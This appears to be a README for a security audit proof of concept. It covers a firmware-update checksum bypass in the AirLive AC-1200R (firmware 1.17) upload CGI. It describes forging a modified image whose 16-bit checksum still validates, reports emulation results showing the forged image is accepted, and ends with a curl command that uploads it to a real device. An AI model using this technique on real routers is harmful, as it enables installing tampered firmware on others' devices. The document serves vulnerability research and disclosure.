# B06-22 — PoC and tooling (AirLive AC-1200R, firmware 1.17)

All steps were run on the Tsinghua server (QEMU 10.2.1, conda env `iotverify` for 7z/capstone/pyelftools).
Nothing here touches a real device: the vendor CGI is executed under emulation only, in a jail / VM without flash.

## Layout
| file | purpose |
|---|---|
| `unpack.py` | zip -> `Airlive_AC1200R_1.17_upg.bin`, CSYS header + `sum16` check, split of the SquashFS (stdlib only) |
| `restore_modes.py`, `build.py` | Codex helpers: restore 7z mode bits / symlinks, build the initramfs from the restored tree |
| `disasm.py` | annotated capstone listing of `fmupload.cgi` (`main`, `checksum16`, `find_mtd_by_name`, `ParseHttpRequest`) |
| `forge.py` | build `vendor.bin`, `tampered.bin`, `forged.bin` and their multipart bodies |
| `run_qemu_user.sh`, `run_qemu_user_trace.sh` | Level 2: run the unmodified CGI under `qemu-mipsel` in a bubblewrap jail |
| `fs_run.py`, `fs/start`, `fs/observe` | Level 1: boot the vendor userland on Malta, drive lighttpd with curl, replay the CGI in the guest |
| `make_shots.py` | collect the raw evidence and render `image/*.png` |

## Static verification
```sh
export PATH=$HOME/.local/go/bin:$HOME/.conda/envs/iotverify/bin:$PATH
RD=<report_dir>; LAB=$RD/_work/lab; mkdir -p $LAB
python3 -I $RD/poc/unpack.py <downloads>/batch_06/airlive/1513568699044119230.zip $LAB      # -> $LAB/_work/{*.bin,fs.sqfs}
mkdir -p $LAB/out; 7z l -slt $LAB/_work/fs.sqfs > $LAB/out/modes.txt; 7z x -o$LAB/_work/rootfs $LAB/_work/fs.sqfs
(cd $LAB && python3 $RD/poc/restore_modes.py)                  # 533 entries, 135 symlinks
python3 $RD/poc/disasm.py $LAB/_work/rootfs/web/cgi-bin/fmupload.cgi $LAB/out/fmupload_main.asm $LAB/out/fmupload_parse.asm
python3 -I $RD/poc/make_shots.py $LAB $RD ~/FirmwareUpdateAudit/tools/shot/shot.py   # raw evidence + image/*.png
```

## Forge the test images
```sh
IMG=$LAB/out/qemu_user
python3 -I $RD/poc/forge.py $LAB/_work/Airlive_AC1200R_1.17_upg.bin $IMG      # IMG_ALIGN=1 (needed under qemu-user)
```
`forged.bin` = vendor image with byte 0x8001 (LZMA kernel stream) inverted and pad byte 0x526001 adjusted so that
`sum16(body[0x14:0x14+len]) == 0` again, i.e. exactly what the CGI's `checksum16` @0x402530 demands.

## Level 2 — qemu-user (unmodified `web/cgi-bin/fmupload.cgi`)
```sh
cd $LAB
for t in tampered forged vendor; do bash $RD/poc/run_qemu_user.sh _work/rootfs $IMG $IMG/$t.bin $t; done
bash $RD/poc/run_qemu_user_trace.sh _work/rootfs $IMG $IMG/forged.bin forged_strace   # -strace, keeps the child visible
```
Observed (exit 0 each): `tampered` -> `document.location.replace("../uploadError.html?Status=33")`;
`forged` and `vendor` -> `document.location.replace("../upgrading.html")`.

## Level 1 — full system (vendor init / rcS / lighttpd)
```sh
cd $LAB; mkdir -p out/fs out/fs_bodies
IMG_ALIGN=0 python3 -I $RD/poc/forge.py _work/Airlive_AC1200R_1.17_upg.bin out/fs_bodies
B06_RESULTS=$LAB/out/fs python3 $RD/poc/fs_run.py $RD/poc/build.py $RD/poc/fs/start $RD/poc/fs/observe out/fs_bodies out/fs
```
One VM (`-name B06-22-poc`), stopped by the driver. Results in `out/fs/` (`0*.txt` raw HTTP responses, `replay.txt`
in-guest CGI replay, `runtime.txt`, `lighttpd.log`, `dmesg.txt`); copies under `../emulation_evidence/report_run_2026-12-29/`.

On the device itself the same request is:
```sh
curl -u admin:<password> -H 'Content-Type: multipart/form-data; boundary=----PoCboundary' \
     --data-binary @forged.bin.body http://<device>/goform/formUpload
```
